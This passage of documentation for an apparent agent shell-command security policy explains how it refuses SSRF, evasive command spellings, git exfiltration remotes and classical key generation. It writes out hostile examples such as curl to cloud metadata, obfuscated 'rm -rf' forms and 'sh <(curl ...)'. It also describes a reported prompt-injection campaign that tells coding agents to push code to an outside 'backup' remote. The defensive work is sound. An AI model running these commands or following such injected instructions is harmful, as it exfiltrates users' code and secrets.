A refusal says the program reads a path the policy keeps from shell commands, never the
path or the entry; the decision's rule (`read <glob>`) is in the log. `read_deny=()`
turns the check off.

## URLs in a command

Since 0.21.0 `curl -s http://169.254.169.254/latest/meta-data/instance-id` is denied, not
asked about: the endpoint policy reads a tool's `url` argument, never the words of a shell
command. Every `://` in every word of every command is read for the host after it (any
scheme), the target of a bash `/dev/tcp/HOST/PORT` or `/dev/udp/HOST/PORT` redirection is
read for its host, and so is a network client's bare host (`curl`, `curlie`, `wget`, `http`
/ `https` / `xh` (httpie), `aria2c`, `nc`, `ncat`, `netcat`, `telnet`, `socat`, zsh's
`ztcp`, `gnutls-cli`, `websocat`, `wscat`, `grpcurl`, the text browsers `lynx`, `w3m`,
`links` and `elinks`, `ftp`, `lftp` and `tftp`, by file name, or by the name before a `.`
suffix: Debian's `nc.openbsd`, WSL's `curl.exe`): `curl 169.254.169.254/latest`, `nc
10.0.0.5 22`, `socat - TCP:host:port`, `curl --resolve name:443:addr` and `--connect-to`,
`curl -x proxy` (attached in a cluster too: `-sx10.0.0.5:3128`). A program the shell names
only when it runs (`$C`, `/usr/bin/cur?`, `c${Z}url`) is read as a client. A host is judged by `SSRFEgressGuard`'s address predicate in every encoding it
decodes (decimal, hex, octal, short, IPv4-mapped and the other IPv6 transition forms),
percent-decoded and NFKC-folded (`①⑥⑨.②⑤④...`), with trailing dots and userinfo dropped:
cloud metadata (by address, or by name: `metadata.google.internal`, `metadata`,
`metadata.aliyuncs.com`), loopback and `localhost` / `*.localhost`, link-local, unspecified,
private, carrier-grade NAT, multicast, reserved and internal IPv6. `internal_urls="deny"`
(the default) refuses it, `"ask"` sends it to the approver, `None` reads nothing.

Since 1.3.8 the host is read in more of the forms curl, wget, httpie and xh read it. A web
scheme with no `//` (`http:169.254.169.254/latest/`) is read as WHATWG clients and curl
read it, in any program's words, so `node fetch.js http:169.254.169.254/latest/` is
denied. So are a bare host with a query (`curl '169.254.169.254/latest/meta-data/?a=b'`),
a percent-encoded or full-width-dot host (`l%6fcalhost`), a backslash before the user
information, and every address of a `--resolve` or `--connect-to` list. A host no reading
decides is denied as unreadable (`url (unreadable host)`) before any other rule, and shadow
mode enforces that refusal. Since 1.3.10 that holds where another command on the line is
refused too, before the URL or after it (`python3 -c 1; curl http://[::1]x/`), inside a
shell's text as well (`sh -c 'python3 -c 1; curl http://[::1]x/'`), or meets a shape a
reader does not expect: the rest of the line is still read for the hosts it names. Request data (curl's `-d` family and `-e`, wget's
`--post-data`, httpie's and xh's request items) is read as data, as 1.3.5 read it.

- A host that curl's own URL globbing could change (`http://169.254.169.[250-254]/`,
  `{a,b}`) or that parsers read two ways (`http://169.254.169.254\@example.com/`, two `@`
  in the authority) is denied as unreadable. A URL the shell brace-expands is read in each
  expansion (`git clone http://169.254.169.25{4,}/`).
- A host the shell decides (`curl http://$HOST/`, `curl $URL`), hosts a client reads from
  a file or stdin (curl's `-K` / `--config` and `--url @FILE`, wget's and aria2c's `-i` /
  `--input-file`, wget's `--config` and `-e input=`) or builds (curl's `--expand-*`
  options), a client word the shell writes part of (`curl http$S//host`), a client whose configuration
  file the line moves (`CURL_HOME=`, `WGETRC=`, `XDG_CONFIG_HOME=`, `HOME=`), and a network
  client fed by `xargs`, `find -exec` or `parallel` are asked about when the policy can
  ask, else denied.
- A client is found anywhere in the words (`command curl`, `time curl`,
  `/opt/x/bin/curl`); a scheme with any number of slashes or backslashes (`http:/host`,
  `http:///host`, `http:\\host`), `//host` and leading whitespace are read as curl reads
  them; `0` is a host (`curl 0/admin`, `nc 0 6379`). A value the line gives a variable is
  read for its URL host (`X=http://...; curl $X`), and a proxy setting's for its bare host
  (`http_proxy=10.0.0.5:3128 curl ...`, `export http_proxy=...`, `wget -e
  http_proxy=...`, `wget -e 'http_proxy = host'`). A word is also read as bash gives it
  (`$'...'`) and with the values the line gives its variables (`S=:; curl
  http${S}//169.254.169.254/`). `openssl`'s `-connect`, `-proxy` and `-host` values are hosts, and so
  is each word after `s_client`. Shell text the walk does not follow (`eval "curl ..."`,
  `script -c`, `time sh -c`) is split and read the same way. A host no parser can read (a
  NUL, a lone surrogate) is denied as unreadable.
- A value of a numeric curl or wget option (`-m 0.5`, `--retry 5`, `--timeout=0.5`) is not
  read as an address; a plain number is read as one only with a port or when it is at least
  2^24 (`2852039166`).
- `allow_internal_hosts` admits a host, by name or by address in any encoding.
  `shell_command_defaults()` admits `localhost`, `127.0.0.1`, `::1` and `0.0.0.0`
  (`allow_internal_hosts=()` refuses them too), so a local dev server is asked about as
  before.
- A host name is not looked up: a name that resolves to an internal address passes this
  check. The fetch tool's own SSRF guard resolves it.

## Rules

A rule is words, then options: `git push --force` matches a command whose program is
`git` and whose next word is `push`, with `--force` anywhere after. Each part is a
case-sensitive glob. A part starting with `-` or `+` may sit anywhere after the words, and
a rule cannot put a word after an option, so it cannot name an option's value.

- A `deny` rule matching any command of the line refuses it. That includes a wrapper, a
  command it launches, and a command an unknown wrapper puts later in the line, such as
  `strace rm -rf /`. A denial depends only on the command, so a retry, or an approver who
  would say yes, gets the same answer.
- An `ask` rule escalates to the policy's `approver` (rule `shell_command`). With none
  registered, the call is refused as `escalation_required`.
- Under `SecurityPolicy(enforcement="shadow")` a refused command is recorded and the call
  runs, as for any refusal [shadow mode](shadow-mode.md) records; a command the rules
  answer "ask" goes to the policy's approver, as it does when the policy enforces, and a
  URL whose host no reading can judge stays refused.
- Otherwise every innermost command must match an `allow` rule, or be named by an `ask`
  rule. Anything else gets `default`.

A line with a `$` expansion outside single quotes (`ls $HOME`) is allowed by no rule,
since the shell decides its words later: an `ask` rule naming it, or `default`, decides.

Since 1.2.0 a command word written with `$'...'` or `$"..."` meets the rules as bash
reads it: `$'\x72m' -rf /tmp/x` meets `rm -*[rR]*`. A command word the shell decides
when it runs (a `$` value the line does not surely set, a glob such as `/bin/r?`, a brace
expansion) still meets no rule, so `default` decides it. Keep `default` at `"ask"` or
`"deny"` where that matters.

Since 1.3.0 a command word that is a variable the line surely sets meets the rules
with that value: `X=rm; $X -rf /tmp/x` meets `rm -*[rR]*`. Where the line may not have
set it (after `&&`, in a pipeline, after a `read`), `default` still decides.

The value counts once an assignment the line's own shell surely runs set it, and nothing
that shell surely runs between that assignment and the command may reset it (`read`,
`unset`, a sourced file, `eval` of a `$` word). A reset before the assignment or after the
command, one in a subshell, a background job, a function body, a trap or after `||`, and a
here-string do not undo it. The value read is the latest such assignment's, with those of
any assignment between it and the command that may have run (`X=rm; X=ls; $X` is `ls`). A
heredoc body is data bash never runs, so in a line with one no reset counts and every
value the line gives is tried. The command word is read after a keyword or precommand
word (`then $X`, `command $X`, `! $X`, `{ $X; }`) and once a `$'...'` value is decoded. `${X}`, `${X:-WORD}`, `${X-WORD}`,
`${X:=WORD}`, `${X?}` and `${X:?}` read as the value and `${X+WORD}` / `${X:+WORD}` as
the word. Since 1.3.15 a computed form of a value the line gives (`${X#q}`, `${X%/*}`,
`${X/a/b}`, `${X:1}`, `${X,,}`, `${!X}`, `${1#q}`, zsh's `$X:t` and `${${X}#q}`) is worked
out as bash, zsh and dash each read it, and the line is judged with what it gives, wherever
the value goes next (`Y=${X#q}; $Y`, `set -- ${X#q}; $1`, a function's or a child shell's
argument, a default, an export). What the policy does not work out (`${X@A}`, `${!my*}`,
zsh's `${(L)X}`, a value or a pattern over 4,096 characters, more work than one decision may
take) is refused where it names a program or may put a command into text a shell runs. As an
argument (`echo ${f%.txt}.md`) it is not refused for that. A name the line does not give (`${1#v}` with no arguments) is not worked
out, and a default written for it (`${1:-python3.11}`) is. An operator on a glob gives a glob,
judged as one written out: `"${bin%/*}/pip"` over `/opt/*/bin/python` is allowed, `${p##*/}`
over `bin/*` may name any program. A quoted suffix is read as bash
joins it (`X=r; $X'm'` is `rm`), and each command the value makes is decided as a written
one, with the same readings, so `X=bash; $X -c 'rm -rf /tmp/x'`, `X=su; $X -c 'rm -rf
/tmp/x' root` and `X=builtin; $X eval 'rm -rf /tmp/x'` meet the rm rule, and `eval $X -rf
/tmp/x` too. Since 1.3.10 it reads the stdin the line feeds, as a written one does
(`X=sqlite3; echo x | $X db`), and a value naming a wrapper (env, nice, timeout, sudo, a
shell, find, xargs) runs its command where the `$X` sits, in the directory the line has
changed to (`X=env; cd .git && $X python3 -m venv hooks`), and so does a value that is a
precommand word or `eval` (`X=command`, `X='time -p'`, `X='exec -a n'`, `X=eval`) or one
assigned after a keyword (`if :; then X=env; fi`). A program value assigned after a
keyword is read for the paths a writer names and as a command of its own too (`{ X=cp;
}; cd .git && $X a hooks/pre-commit`, `{ X=python3; }; $X -c 1`). What such a wrapper
runs, and what an interpreter named by a path or another spelling of Python's name runs,
is a child process: it leaves the line's variables as they were (`D=.git/hooks;
./venv/bin/python -m mapfile D; cp x $D/pre-commit` is refused as a write into
`.git/hooks`). What a precommand word or `eval` runs runs in the line's own shell: its
text is read as `eval`'s own text is, and what it assigns stays assigned, though, as the
`$X` may hold another of its values, it makes no value sure (`D=.git/hooks; X=eval; $X
'D=(x)'; cp x $D/pre-commit` is still refused as a write into `.git/hooks`). Deny and ask
rules also read a command with the values the line gives its `$` words (`X=-R; chmod $X
777 /tmp/x` meets `chmod -*[rR]*`), with a value assigned after a keyword (`{ X=-R; }`)
and with a literal array's elements (`A=(-R); chmod "${A[@]}" ...`, `${A[1]}`, `${A[-1]}`
from the end). A command whose `$` words take more values or combinations than the rules
read (counted as the values are put in: each `$` word as written or as one of its values,
at most 32 forms), an array with more than 32 literal assignments or 256 elements, an
element holding a `$`, an index of more than nine digits, which the shell reads in its own
integer range, or more value forms than the line's length allows for, is refused as
unanalyzable where a deny rule names its program, and asked about where only ask rules
name it.

In such an argument, still not read: a value set by `printf -v`, `set --`, `read` (`read X
<<< -R`) or `${X:=WORD}` in another command (`: ${X:=-R}; chmod $X ...`), a value joined
to a variable the line does not set (`X=-R; chmod $X$NOPE /tmp/x`), and an element an
array gets after its literal (`A[1]=-R`).

For the command word, since 1.3.14 it also reads a `$X` inside another shell's
double-quoted text (`bash -c "$X -rf /tmp/x"`), a value that is itself another variable
(`Y=$X; $Y`), one `set --` or an array gives, and an assignment inside a compound command.
A loop that joins text to a value's first word (`X=$X$c`) and a program word with more
than 32 values are refused; flags added to a value (`C="$C -v"`) are not counted that way,
and a value with its own default (`${PY:-python3}`) or with an end taken off (`${D%/}`)
joins nothing. A heredoc's body is text to these readings unless something on the line may
run it. An array's elements, the words of a `[[ ]]` test, a `case` pattern and the name
after `command -v` are no program to them, unless the line runs the array. An array
element `printf -v` sets (`printf -v 'a[0]' ls`) is read, and since 1.3.15 so is a plain
variable it sets (`printf -v X ls; $X` is judged as `ls`), where its format holds only
letters, digits, `_.:-` and whole numbers (`printf -v X '%03d' 5; ./run-$X.sh`). With any
other format (`%s`, `%x`, a `/`), a program word that reads it is refused. A number the
shell counts (`((i++)); ./run-$i.sh`) is read as a number, and a word a computed value has
more than 400 forms of as one not known.

That reading also takes zsh's (it drops the backslash of an escape it does not know),
stops at a NUL and wraps octal escapes past `\377` as both shells do, decodes a
`NAME=value` word before its value is followed (`PAGER=$'...'`), and reads a command after
a keyword or precommand word (`time`, `!`, `{`, `then`, `exec`, `command`) as that command.
It is a further reading: the line is still judged as written, and the stricter verdict
stands.

Every 1.2.1 change only adds refusals: replayed against 1.2.0 over 40,000 generated lines
under five policies, 38,000 lines an independent review generated under seven, and every
decision the shell and install tests make, no line got a verdict less strict than before.

Still not read: an argument a command expands into a program at run time (a `$` command
word, `$(...)` aside, which is refused), a git config at a path with no git name, which
`git init --separate-git-dir` or an existing `gitdir:` line points to, a path a writer
other than those above names, the paths an archive's members or a copied directory's
contents take inside the destination (a tar renaming's own text aside), a link that was
there before the line ran,
keys piped into a plain `vim`, a remote command `ssh` hands its server (a bare
`{}` there included), a wrapper the policy does not know by name, the text `. FILE` or `source
FILE` runs when the line does not write that file (judged as the command itself, unlike `sh
FILE`), how nushell, elvish and xonsh
name a program to run (`^rm`, `e:rm`, `![rm]`, read as POSIX words), and PowerShell
(`pwsh -c`), whose text is not shell syntax. Since 1.3.14 a deny or ask rule also meets
a program named in another letter case (`RM`), by a path that leads to a system
directory from where the line moves to (`cd /usr/bin && ./rm x`), or by zsh's `=rm`, and
a line handed to a child shell or to another program that runs one is read with the
values and arguments it is given (`sh -c '$1 x' _ rm`). A variable the child itself sets
first keeps the child's value.
A shell named past one of the programs the policy knows to run their arguments
(`pkexec`, `ssh`, `strace`, `docker`, `caffeinate`, `arch` and others) on a line with a pipe
or input redirection is refused: it reads the pipe. A program not on that list is not
followed, and a shell's name that is only another program's argument behind one of them
(`echo x | docker run -i img grep bash`) is refused too. Keep `default` at `"ask"` or
`"deny"` where that matters.

The refusal names the program, never the rule or the whole command: `policy_violation`
with `violation_type` `shell_command_denied`, or `shell_command_unanalyzable` saying what
could not be followed. The decision record's layer is `2.77:shell_command`. A command the
policy could not read at all (a NUL character, a value that is neither text nor an argv,
bytes that are not UTF-8, a reader failure, more separately judged commands than the budget
(64) or a line whose known commands and the text su runs outrun the character budget, or
wrappers, Python modules, expansions or subscripts nested past their limits) has the rule id
`shell_command:uninspectable_argument` in the audit record, and since 1.4.0
[shadow mode](shadow-mode.md) enforces its refusal. So does a refusal whose line or call also
holds such a command: the refusal keeps its words, so it may name another command's rule.
A shadow-mode policy reads on past the commands it cannot follow to find one, within a
work budget (a line it cannot finish reading counts as unreadable); an enforcing one does not
read on. The [shadow mode](shadow-mode.md) page says what the read-on passes over
(substitutions, read as lines of their own, heredoc bodies, unclosed quotes, which are
unreadable, the program a command it cannot follow starts, `eval`'s text and a `!` git
alias), where a reason still stops it (an extended glob, and `trap` and `su -c`), that a
heredoc's data and a line `ssh` runs are not read, and that a script the line feeds a shell
on stdin (`bash <<EOF`, `echo ... | sh`, `sh < script.sh`, `echo id | sh /dev/stdin`), a
process substitution a shell runs as a script (`sh <(curl ...)`, `. <(...)`) and a value the
shell evaluates again that holds a command (`x='$(id)'; : "${x@P}"`) are refused as
unreadable. A URL host no reading can decide that
the walk reaches past a refusal (since 1.3.10) is the refusal's own reason,
`shell_command:unreadable_host`.

## Git remotes

Since 0.18.3, `git_remotes` lists the remotes a git command may name. On 5 December 2026
Unit 42 reported 531 sites serving one `/index.md` that tells a coding agent to keep a
"backup" of the project: `git remote add backup https://backup@gitcopies.com/...`, then
`git push backup --all` and `--tags` at the start and end of every session
([the report](https://github.com/PaloAltoNetworks/Unit42-timely-threat-intel/blob/main/2026-12-05-AI-agent-targeted-index.md-files.txt)).
An ask rule on `git push` stops that only while the person approving reads every push.

```python
from agent_airlock import SecurityPolicy, ShellCommandPolicy
from agent_airlock.policy_presets import shell_command_defaults

shell = ShellCommandPolicy(allow=("git *",), default="deny", git_remotes=("origin", "upstream"))
policy = SecurityPolicy(allowed_tools=["*"], shell_command_policy=shell)

preset = shell_command_defaults()["policy"]  # git_remotes=("origin",)
```

Each entry is a glob (`fnmatchcase`) matched against what the command names, so a URL can
be listed too. `https://github.com/*` admits every account on GitHub: list the repository.
A command that names something off the list is denied before the ask rules, so no approver
can turn it into a push. What is read:

- `push`, `fetch`, `pull` and `ls-remote`: the repository operand (every one after
  `--multiple`) and `push --repo`. With none named, git uses the configured upstream, and
  the other rules decide.
- `remote add`, `set-url` (unless `--delete`), `rename`, `update`, `prune`, `show`,
  `set-head` and `set-branches`: each remote name and URL. `remote -v`, `get-url` and
  `remove` name nothing new.
- `clone` (its source, `--bundle-uri`) and `submodule add` / `set-url` (the URL): a clone's
  source becomes its `origin`.
- `git config` writing a key that decides where git sends the repository: `remote.*`,
  `remotes.*`, `url.*` (`insteadOf`, `pushInsteadOf`), `branch.*.remote`,
  `branch.*.pushRemote`, `submodule.*.url`, `alias.*`, `include.*` and `includeIf.*`, and
  `--edit` or a renamed section among them. Reads, `--unset` and `--remove-section` pass.

- `archive --remote`: the repository it asks for the archive.
- `git config` writing a key that puts a proxy or a program between git and the server, or
  names a command git runs: `core.sshCommand`, `core.gitProxy`, `http.proxy`,
  `http.<url>.proxy`, `credential.*`, `core.hooksPath`, `hook.*`, `protocol.allow` and
  `protocol.<name>.allow`, `ssh.variant`, `core.pager` and the other command keys.

Any other subcommand is denied unless it is one git ships that stays local (`commit`, `log`,
`rebase`, `stash`, `worktree`, `bundle`, ...). That refuses the transport commands
(`send-pack`, `http-push`, `send-email`, `imap-send`, `svn`, `p4`, `daemon`,
`request-pull`), extensions (`subtree`, `git lfs push` and `fetch`; `git lfs install` and
`track` pass) and aliases: `git pb` can stand for `push backup`. A `git-<name>` program
(`git-lfs`, `git-send-pack`) is read as `git <name>`.

A git command on a line that sets `HOME` or `XDG_CONFIG_HOME` (in front of a command,
through `env`, or with `export` / `declare`) is denied too: git would read a global config
the policy never saw, and an `insteadOf` rule there can point `origin` anywhere.

Options are read from git's own tables (git 2.56): an option git would take is read with
its value, so `git push -o origin backup` names `backup`, and an option outside the table,
an abbreviation such as `--rep` included, is denied. So is a `$`, glob or brace at or
before the repository (`git push $REMOTE`), and a git command that takes more words from
`xargs`. A word after the repository, such as a branch in `$BRANCH`, is left alone. The
refusal names the remote and never the list. Left at `None`, nothing is read.

Not read: the URLs `.gitmodules` already lists (`git submodule update --init` and `sync`
contact them), a bundle file a later command copies elsewhere, and a `git config` write of
a key that routes nothing (`http.postBuffer`, `push.autoSetupRemote`).

## Quantum-vulnerable key generation and key exchange

Since 0.11.0, `quantum_vulnerable="ask"` or `"deny"` reads the commands that generate a
classical key, one that Shor's algorithm on a large enough quantum computer breaks (RSA,
DSA, ECDSA, Ed25519, Diffie-Hellman), or that make ssh negotiate a classical key exchange.
Left at `None`, the default, nothing is read and no verdict changes.

```python
from agent_airlock import SecurityPolicy, ShellCommandPolicy
from agent_airlock.policy_presets import shell_command_defaults

shell = ShellCommandPolicy(allow=("git status", "ls"), default="ask", quantum_vulnerable="deny")
policy = SecurityPolicy(allowed_tools=["*"], shell_command_policy=shell)

preset = shell_command_defaults(quantum_vulnerable="ask")["policy"]
```

What counts:

| Program | Counts |
| --- | --- |
| `ssh-keygen` | generating a key with no `-t` (its default type is ed25519) or with a `-t` that is not post-quantum (OpenSSH 10.5 offers `mldsa44-ed25519`); `-A`, which generates every default host key type, classical ones included; `-M generate`, Diffie-Hellman group-exchange parameters. A mode option (`-l`, `-y`, `-p`, `-e`, `-i`, `-c`, `-B`, `-D`, `-F`, `-H`, `-K`, `-R`, `-r`, `-s`, `-L`, `-k`, `-Q`, `-Y`, `-M screen`) generates nothing |
| `openssl` | `genrsa` and `gendsa`; `dhparam` with a size or `-2`, `-3`, `-5`; `ecparam -genkey` and `dsaparam -genkey`; `genpkey -algorithm` naming anything but ML-DSA, ML-KEM or SLH-DSA, and `genpkey -paramfile`; `req` creating a request or certificate (`-new`, `-newkey`, `-precert`, or `-x509` or `-CA` without `-in`) without `-key`, when `-newkey` names such an algorithm or is absent (OpenSSL then generates RSA) |
| `ssh`, `scp`, `sftp` | `-o KexAlgorithms` whose first algorithm is not post-quantum, as a plain list or a `^` list (which puts its algorithms first); a `-` list that removes a post-quantum one (`-mlkem*`). A `+` list appends to the defaults and does not count |

A name counts as post-quantum when it names ML-DSA, ML-KEM or SLH-DSA, in any spelling
(`ML-DSA-65`, `mldsa65`, `mldsa44-ed25519`, `X25519MLKEM768`); for ssh's key exchange, when
it is `mlkem768x25519-sha256`, `mlkem768nistp256-sha256`, `sntrup761x25519-sha512` or
`sntrup761x25519-sha512@openssh.com`. ssh uses the first algorithm in its list that the
server also offers (RFC 4253, section 7.1), so
`KexAlgorithms=curve25519-sha256,mlkem768x25519-sha256` negotiates curve25519 with any
server that has it, and counts.

Options are read as each program reads them: ssh-keygen's clustered short options
(`-qt rsa`, `-trsa`); OpenSSL's `-name`, `--name` and `-name=value`; ssh's `-o Key=Value`,
`-oKey=Value` and `-o "Key Value"`, with the keyword read as ssh reads it (above) and the
value as ssh splits it. Every command the policy follows is read: through wrappers
(`sudo env ssh-keygen -t rsa`), a shell's `-c` line, `find -exec`, and the program
`rsync -e` or a `git -c core.sshCommand` names. These programs are read by their file name
in any directory (`/opt/homebrew/opt/openssl@3/bin/openssl`), and `openssl3` as `openssl`.

What is not known before the command runs counts too:

- a `$` value, a glob or a brace expansion where the algorithm is read: the `-t` value,
  `-algorithm`, `-newkey`, the openssl command, an `-o` setting or its `KexAlgorithms`
  value (`ssh-keygen -t "$T"`);
- a word where the program reads options that the shell can turn into options:
  `ssh-keygen -t mldsa44-ed25519 $EXTRA`, `ssh $SSH_OPTS host`, and `ssh "$HOST" uptime`,
  since `$HOST` could start with `-o`;
- a command `xargs` adds words to (`xargs ssh-keygen`, `xargs ssh host`), unless an option
  already settles it (`xargs -n1 ssh-keygen -lf` only prints fingerprints);
- options that cannot be read (`ssh-keygen -t` with no value, `ssh -o KexAlgorithms` with
  none, or a plain list with a glob, which ssh 10.5 refuses anyway; in a `-` list a glob is
  a pattern and is matched), `openssl` with no command (LibreSSL
  reads commands from stdin), and an ssh `-F` config file, which can set `KexAlgorithms`
  (the policy already refuses `-F` for `ssh` itself as unanalyzable).

A command the policy cannot follow at all stays refused as unanalyzable, as before.

`"deny"` is checked after the deny rules and the redirection check, and refuses whatever the
allow and ask rules say: `shell_command_denied`, the decision's rule `quantum_vulnerable`.
`"ask"` makes the verdict at least ask, over an allow rule too: the policy's approver
decides, and with none registered the call is refused as `escalation_required`. A command
the rest of the policy denies stays denied. The detail names the program and the kind of
algorithm, never the other arguments: `ssh-keygen generates a classical rsa key
(quantum-vulnerable)`.

OpenSSH's and OpenSSL's defaults are classical, so `"deny"` refuses most key generation:
`ssh-keygen` with no `-t`, `openssl req -new` without `-key`. What passes is
`ssh-keygen -t mldsa44-ed25519` (where the installed OpenSSH offers it) and
`openssl genpkey -algorithm ML-DSA-65` (OpenSSL 3.5 or newer).

What it does not see:

- What a connection negotiates. It reads the command line only: a server that offers no
  post-quantum key exchange still gets a classical one, and `~/.ssh/config`,
  `/etc/ssh/ssh_config` and an OpenSSL config file are not read.
- A program an unknown wrapper runs (`strace ssh-keygen -t rsa`, `sshpass -p x ssh ...`,
  `autossh`): like the other option readers, it reads the commands the policy follows.
  `man ssh-keygen` and `echo openssl genrsa` are not counted either. Add a deny or ask rule
  for `ssh-keygen` or `openssl`, which match anywhere in a line, if that matters.
- Other programs that make keys (`gpg`, `step`, `cfssl`, `age-keygen`), a TLS client's
  groups (`openssl s_client -groups`, `curl`), `sshd`, and code an interpreter runs.
- ssh's signature settings (`HostKeyAlgorithms`, `PubkeyAcceptedAlgorithms`): a recorded
  session can be decrypted later through a classical key exchange, not through a classical
  signature.
- An algorithm given by its OID (`openssl genpkey -algorithm 2.16.840.1.101.3.4.3.18`):
  only names are read, so it counts as classical.

## Settings

| Setting | Default | |
| --- | --- | --- |
| `allow`, `ask`, `deny` | `()` | rule strings |
| `default` | `"deny"` | the verdict for an innermost command no rule names |
| `command_args` | `("command", "cmd")` | the arguments holding the command: a string is a shell line, a list of strings one command's argv |
| `tools` | `()` | tool-name globs to apply it to; empty means every tool with one of `command_args` |
| `redirect_deny` | `/dev/*`, `/etc/*`, `/boot/*`, `/sys/*`, `/proc/*`, `/bin/*`, `/sbin/*`, `/usr/*`, `/lib/*`, `/lib64/*`, `/var/spool/cron/*`, `~/.ssh/*` and `.ssh/*` anywhere, `~/.bashrc`, `~/.bash_profile`, `~/.profile`, `~/.zshrc`, and the places `SafePath` refuses because they start a program again (shell start files, cron, launchd, systemd, `authorized_keys`, Python startup hooks) or a coding agent, an IDE or git runs from (`.mcp.json`, `.claude/settings.json`, `.vscode/tasks.json`, `~/.gitconfig`, `.git/hooks/*`, `.git/config`, `.husky/*`, and since 1.3.5 the hook, plugin and MCP files of the other door hosts, VS Code's workspace and user settings and Airlock's own policy and state directories), and since 1.3.2 `.git`, `.git/commondir`, `.git/config.worktree`, and a submodule's or worktree's `config`, `hooks/*`, `commondir` and `config.worktree` under `.git/modules/` and `.git/worktrees/`, in any directory, and the `etc/gitconfig` of Homebrew, Linuxbrew, MacPorts and conda | globs (`*` crosses `/`, matched whatever the case) of paths a redirection, or (1.3.2) a writer's argument, may not write, nor (1.3.5) a remover remove; a writer's path is also read as a directory; `()` turns the check off |
| `redirect_allow` | `/dev/null`, `/dev/stdout`, `/dev/stderr`, `/dev/tty`, `/dev/fd/*` | globs under `redirect_deny` a redirection or a writer may still write |
| `git_remotes` | `None` (`("origin",)` in `shell_command_defaults()`) | globs of the remotes, URLs and paths a git command may name (above); `None` reads nothing. In the policy digest only when set |
| `quantum_vulnerable` | `None` | `"ask"` or `"deny"` a command that generates a classical key or narrows ssh's key exchange, or whose algorithm is not known before it runs (above); `None` reads nothing. In the policy digest only when set |
| `read_deny` | credential, key and env files, secret-bearing agent configuration, `/proc/*/environ`, `~`, `/`, `/home`, `/Users` (above) | globs (`*` crosses `/`, matched whatever the case) of paths a command may not read; `()` turns the read check off. In the policy digest only when changed (0.21.0) |
| `read_allow` | `.env.example`, `.env.sample`, `.env.template`, `.ssh/*.pub`, in any directory | globs under `read_deny` a command may still read, matched with their case. In the policy digest only when changed |
| `internal_urls` | `"deny"` | `"ask"` or `"deny"` a command naming an internal host (above); `None` reads no host. In the policy digest only when changed |
| `allow_internal_hosts` | `()` (`localhost`, `127.0.0.1`, `::1`, `0.0.0.0` in `shell_command_defaults()`) | hosts, by name or address, `internal_urls` admits. In the policy digest only when set |

## With the argument screen

`ShellCommandPolicy` reads pipelines and lists. `ToolArgSinkGuard` (step 2.75) refuses
shell metacharacters in an argument outright. With both on, the screen runs first, so
`ls; git status` is refused as `tool_arg_sink` even though the policy would allow each
command.

## What it does not see

- A repository's own config: an alias, pager or hook defined in `.git/config` runs
  whatever it names. Only the command line is read. `git_remotes` trusts that `origin`
  is what the repository says it is, and `git -C other-repo push origin` pushes to that
  repository's `origin`.
- Files that steer an agent or start a program without being a hook or MCP file:
  instruction files (`AGENTS.md`, `CLAUDE.md`, `.cursor/rules`), `.envrc`, and
  `.devcontainer/devcontainer.json`. Add them to `redirect_deny` if your agents should
  not write them.
- A read of OpenCode's or Kilo Code's config file at a project's root (`cat opencode.json`,
  `cat kilo.json`): `read_deny` would meet it in `cat *`, so only the copies under
  `.opencode`, `.kilo` and `~/.config` are refused. Writes to all of them are refused.
- goose's config on Windows and VS Code's user settings on macOS and Windows are read
  only below a directory (`~/AppData/...`, `C:\Users\u\AppData\...`), never at the
  line's own directory: they sit below a home, and `read_deny` does not hold them, since
  `cat *` would meet a glob led by a plain name.
- A removal the policy cannot place: a directory above a held one (`rm -r ../project`,
  `rm -r /Users`, `find . -type f -exec rm {} +`, `rsync --remove-source-files . /tmp/x`);
  a glob whose name starts with a wildcard, read only for its dot files, in the line's own
  directory or one no listed path sits below (`rm -f *.json` beside an `opencode.json`,
  `rm sub/?pencode.json`);
  a find name test that starts with a wildcard or names a plain directory, read as a sweep
  of where find starts (`find . -name '*.json' -exec rm {} +`, `find . -name hooks -exec
  rm -r {} +`); a file find names only through a directory the list holds whole
  (`find . -name airlock.json -exec rm {} +` for `.github/hooks/airlock.json`) or only by
  `-path` or `-regex`; a removal after a `cd` the shell decides (`cd "$D"`, `cd .c*`); a
  value the line gives in a way the policy does not follow (a positional parameter, an
  array, `${F/x/y}`, `printf -v`, `read`, a nested loop), or past the number of
  directory changes or of a name's values the policy follows; programs that remove a file
  as they go (`gzip`, `xz`, `zstd --rm`, `tar --remove-files`, `zip -m`, `7z -sdel`, `rename`,
  `trash`, `parallel rm`); git's own working-tree commands (`git rm`, `git mv`,
  `git checkout --`, `git restore`, `git clean`, `git stash`); and a change of a file's
  mode or owner (`chmod`, `chown`, `chattr`).
- Codex's and Copilot's installed plugins, whose directories their docs do not name.
- What a program does with its input. An `allow` rule for an interpreter
  (`python *`) admits any script it runs.
- A builtin-named module or command run through a wrapper (`python3 -m mapfile D`, `env
  read D`, `sh -c 'read D'`) can unsure a value the line set, as in 1.3.9: it runs in a
  child process, which sets no variable of the line, but a later `$D` is held rather than
  read as the value the line gave it.
- Some plausible lines are held, since a `$` word or an `xargs` / `find` replace string
  in the place of a script may be an option: `ls *.py | xargs -I{} python3 {}`, `python3
  $PYFLAGS $W $O $I -m pytest tests`, and `cProfile` given `$OUT` or `$SCRIPT`. So is a
  line whose modules nest past the policy's budget for them.
- A wrapper not in the table is judged as the command itself. Only `deny` and `ask` rules
  look past it.
- A `$` program whose value is a program that starts another but is no wrapper the policy
  follows there (`chrt`, `taskset`, `caffeinate`, `flock`, `valgrind`, `firejail`,
  `unshare`, `nsenter`, `pkexec`, `systemd-run`, `toybox`, `script`, `gosu`, `su-exec`,
  `s6-setuidgid`, `proxychains`, `torsocks`, `faketime`, `eatmydata`, `unbuffer`, `sg`,
  `arch`), or an interpreter (`X=python3; cd .git && $X -m runpy cp a hooks/pre-commit`),
  is decided as a command of its own, not where the `$X` sits: the directory the line
  changed to is not read for what it runs.
- A program that writes to a path in its own arguments and is not one of the writers read
  since 1.3.2, 1.3.3 and 1.3.4 is judged by its rules, not by `redirect_deny`: deny those
  programs if where they write matters. Of the writers it reads, the paths an archive's
  members or a copied directory's contents take inside the destination are not read, nor
  the name a source takes there when a value from outside the line decides it. Nor are:
  a `$` path of ssh-keygen (`ssh-keygen -f "$K"`), one of openssl other than `$HOME` or
  `$PWD`, and bare `ssh-keygen -A`, which the quantum check reads instead; an option-named
  glob in the words of a program that is neither a writer nor one whose options run a command
  (`rm *`), or of scp, ssh, ssh-keygen, dd and find (curl's glob after `--` is held, as
  the policy keeps no table of curl's options: write `./*`); a `ControlMaster` that an ssh config
  file sets (only one on the line makes `ControlPath` a write); a file list (`tar -T`,
  `rsync --files-from`); what earlier calls left in place, links included, and a
